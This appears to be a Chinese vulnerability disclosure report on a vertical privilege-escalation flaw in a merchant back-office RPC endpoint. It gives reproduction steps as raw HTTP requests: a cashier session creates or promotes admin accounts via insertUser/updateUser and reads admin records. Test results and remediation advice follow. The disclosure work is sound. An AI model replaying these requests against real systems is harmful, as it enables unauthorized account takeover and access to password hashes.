# UhuoBmb 商户后台 RPC 垂直越权（无角色 / 无归属校验）

## 一、漏洞概述

商户后台 `/UhuoBmb/Manager` 是通用 JSON RPC 入口（`com.nyy.Remoting`），由请求体里的 `beanName` + `method` 直接决定调用哪个后端 Manager 方法。该入口只在**会话层**判断「是否登录」，**完全不做方法级授权与数据归属校验**：

- `UserShopManager.insertUser`：`roleid`（角色）由请求体任意指定，服务端不校验调用者自身角色 —— 最低权限收银员（`roleid=syy`）可直接创建 `roleid=dpa` 商户管理员。
- `UserShopManager.updateUser`：同上，且不需旧口令、不校验 `uid` 是否属于自己 —— 可把**任意存量账号**的角色字段改成 `dpa`。
- `UserShopManager.getUser`：不校验归属，收银员可读管理员的账号记录。

即：**「13 项菜单的收银员账号」↔「31 项菜单的商户管理员账号」之间只隔一条 RPC 调用**，攻击者无需任何管理员凭据即可接管整个商户后台（本次为 mid=10007）。

## 二、影响

- **权限提升**：收银员/店员 → 商户管理员（`dpa`），获得店铺配置、桌台、打印、店铺海报、统计查询、收款/结算、**帐号权限 / 角色管理 / 用户管理**、会员、优惠等 31 项功能；管理员页 `bmb_role_security.jsp` 由 302 变 200。
- **账号接管链**：`updateUser` 可改任意账号角色；结合同族缺陷 `kb.UserShopManager.updPassword2`（无旧口令重置）与 `SaleManager.getMainSale`（回读整行含 `$1$` MD5-crypt `upass`），形成「收银员 → 管理员 → 全部账号/口令哈希」接管链。
- **真实业务写权限**：可改店铺联系方式/营业配置、发优惠券、改结算方式、管理会员储值。
- **多租户同类面未闭环**：`/KbBmb/Manager` 的 `kb.UserShopManager` 具备相同 RPC 形态（本次未跨租户验证，列为未测面）。

## 三、复现步骤

### 前置条件
1. 源站可达（直连 `:8080` 免 Host，或 `:80` + `Host: <商户后台域名>`）。
2. 任意 UhuoBmb 后台有效会话，**最低到收银员（syy）即可**。
3. 报文必须带 `X-Requested-With: XMLHttpRequest` 与 `Content-Type: application/json;charset=UTF-8`（否则回 12B「参数异常」）；会话需同时持有 `JSESSIONID` + `SERVERID` + `SERVERCORSID`（SLB 粘性）。

### Step 1 — 收银员登录
```http
POST /UhuoBmb/Manager HTTP/1.1
Host: <shop-vhost>
Content-Type: application/json;charset=UTF-8
X-Requested-With: XMLHttpRequest

{"para":{"user":"<syy_user>","password":"<pass>"},"beanName":"BmbLoginManager","method":"checkUser"}
→ {"Status":true,"Msg":"success","Data":null}   # Set-Cookie: JSESSIONID/SERVERID/SERVERCORSID
```

### Step 2 — 确认最小权限（基线）
```http
POST /UhuoBmb/Manager
Cookie: <syy 会话>
{"para":{},"beanName":"MenuManager","method":"getRoleSecurity"}
→ 13 项菜单（菜品管理/菜品信息/套餐/配菜/厨打/餐具/桌台等收银面）

GET /UhuoBmb/bmb_role_security.jsp  (Cookie: <syy 会话>)
→ HTTP 302 0B   # 管理员页被拦
```

### Step 3 — 漏洞点：syy 会话直接建 dpa 管理员
```http
POST /UhuoBmb/Manager
Cookie: <syy 会话>
{"para":{"roleid":"dpa","ucode":"<new_ucode>","uname":"x","upass":"<P@ss>"},"beanName":"UserShopManager","method":"insertUser"}
→ {"Status":true,"Msg":"success","Data":null}
```
反向对照：不传 `roleid` 建出的账号 `roleid=""`、`getRoleSecurity` 返回 `[]` —— 角色完全由请求体控制。

### Step 4 — 新账号独立登录并验证
```http
POST /UhuoBmb/Manager            # 独立 cookie jar
{"para":{"user":"<new_ucode>","password":"<P@ss>"},"beanName":"BmbLoginManager","method":"checkUser"}
→ {"Status":true}

GET /UhuoBmb/main.jsp                    → HTTP 200 9291B  <title>商户后台</title>
POST {"para":{},"beanName":"MenuManager","method":"getRoleSecurity"}
   → 31 项菜单，roleid=dpa
GET /UhuoBmb/bmb_role_security.jsp       → HTTP 200 20920B  (对 syy 为 302)
GET /UhuoBmb/bmb_user_shop.jsp           → HTTP 200 34316B  <title>用户管理</title>
GET /UhuoBmb/bmb_cuxiao.jsp              → HTTP 200 18251B  <title>活动促销</title>
```

### Step 5 — 同族第二写口：updateUser 改任意账号角色（更直接）
```http
POST /UhuoBmb/Manager   Cookie: <syy 会话>
{"para":{"uid":"<uid>","roleid":"syy","uname":"x"},"beanName":"UserShopManager","method":"updateUser"}
→ {"Status":true,"Msg":"success"}

POST  {"para":{"uid":"<uid>"},"beanName":"UserShopManager","method":"getUser"}
→ [{"uid":<uid>,"roleid":"syy","ucode":"...",...}]   # 原为 dpa，写穿透成功；验完改回 dpa
```
可直接把**存量账号**提权成 dpa，无需新建（隐蔽性更好）。

### Step 6 — 越权读管理员记录
```http
POST /UhuoBmb/Manager   Cookie: <syy 会话>
{"para":{"uid":"<admin_uid>"},"beanName":"UserShopManager","method":"getUser"}
→ [{"uid":<admin_uid>,"roleid":"dpa","ucode":"...","mid":<mid>}]
```

### Step 7 — 回收
```http
POST /UhuoBmb/Manager   Cookie: <syy 会话>
{"para":{"uid":[{"uid":"<new_uid>"}]},"beanName":"UserShopManager","method":"deleteUser"}
→ {"Status":true,"Msg":"success"}
# getUserList(ucodeoruname=<前缀>) → {"RecordInfo":"[]","CntInfo":"[{\"cnt\":0}]"}
```
`deleteUser` 的 `uid` 必须是对象数组（`[{"uid":<uid>}]`）；传字符串会返回「系统繁忙」。

## 四、证据（实跑回显摘要，2026-11-03 12:22–12:50 UTC）

| 动作 | 结果 |
|---|---|
| syy 登录 / 菜单 | `{"Status":true}` / 13 项；`bmb_role_security.jsp` → 302 0B |
| syy → `insertUser roleid=dpa` | `{"Status":true,"Msg":"success"}` |
| 新账号登录 / 主页 | `{"Status":true}` / `main.jsp` 200 9291B `<title>商户后台</title>` |
| 新账号菜单 / 管理员页 | 31 项 dpa / `bmb_role_security.jsp` 200 20920B（syy 为 302） |
| syy → `updateUser uid=<dpa 账号> roleid=syy` | `{"Status":true}`；`getUser` 回读 roleid=syy，随后改回 dpa |
| syy → `getUser uid=<admin_uid>` | 读到管理员记录（roleid=dpa） |
| 回收 | `deleteUser` 对象数组形态 success；`getUserList` cnt=0 |

## 五、边界与坑
- `/UhuoBmb` 口径调 `kb.UserShopManager.updPassword2` 返回「系统繁忙」（该口径只在 `/KbBmb` 端点可用）；
- `RoleSecurityManager.insertRole` 对被约束会话亦返回「系统繁忙」；
- `SaleManager.getMainSale` 对新账号返回「检索不到店铺信息！」→ 菜单提升 ≠ 店铺数据授权完全等同，不能宣称与 admin 在数据面一致；
- 未取得 WebShell / 命令执行（后台上传落 OSS 静态桶，`.jsp` 不解析）。

## 六、修复建议
1. 全量 Manager 方法做服务端 RBAC：会话 roleid 只能调用其菜单授权的方法；`insertUser/updateUser/deleteUser/updatePass/updPassword2` 等仅 dpa 及以上可调。
2. `roleid` / `uid` 不得由请求体决定或需归属校验，服务端固定写入最低角色并由管理员单独授权。
3. 返回体剔除 `upass` 等敏感字段；口令改 bcrypt/argon2。
4. 收银员账号强制改密并加失败锁定。